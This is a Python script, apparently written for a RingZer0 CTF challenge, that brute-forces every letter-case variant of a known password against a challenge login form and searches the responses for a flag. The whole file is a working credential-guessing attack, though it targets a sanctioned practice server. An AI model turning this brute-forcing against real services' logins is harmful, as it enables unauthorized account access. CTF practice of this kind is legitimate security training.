#!/usr/bin/env python3
import itertools
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10356/"
LOGIN = "EROTLUND"
PATTERN = "ATS2HM"


def variants(s):
    positions = [i for i, ch in enumerate(s) if ch.isalpha()]
    for bits in itertools.product([0, 1], repeat=len(positions)):
        chars = list(s.lower())
        for bit, pos in zip(bits, positions):
            chars[pos] = chars[pos].upper() if bit else chars[pos].lower()
        yield "".join(chars)


def attempt(password):
    jar = urllib.request.HTTPCookieProcessor()
    opener = urllib.request.build_opener(jar)
    body = urllib.parse.urlencode({"login": "login", "user##login": LOGIN, "user##password": password}).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-ctf-case-finalize/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    try:
        with opener.open(req, timeout=8) as r:
            text = r.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        text = e.read().decode("utf-8", errors="replace")
    clean = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", text)).strip()
    flag = re.findall(r"FLAG-[A-Za-z0-9_-]+", clean)
    if flag or ("Invalid credentials" not in clean and "Password case is wrong" not in clean):
        print(f"password={password}")
        print(clean[:2500])
        if flag:
            print(f"CANDIDATE={flag[0]}")
        return True
    print(f"miss {password}: {'case' if 'Password case is wrong' in clean else 'invalid'}", flush=True)
    return False


def main():
    for pw in variants(PATTERN):
        if attempt(pw):
            return
    raise SystemExit(1)


if __name__ == "__main__":
    main()
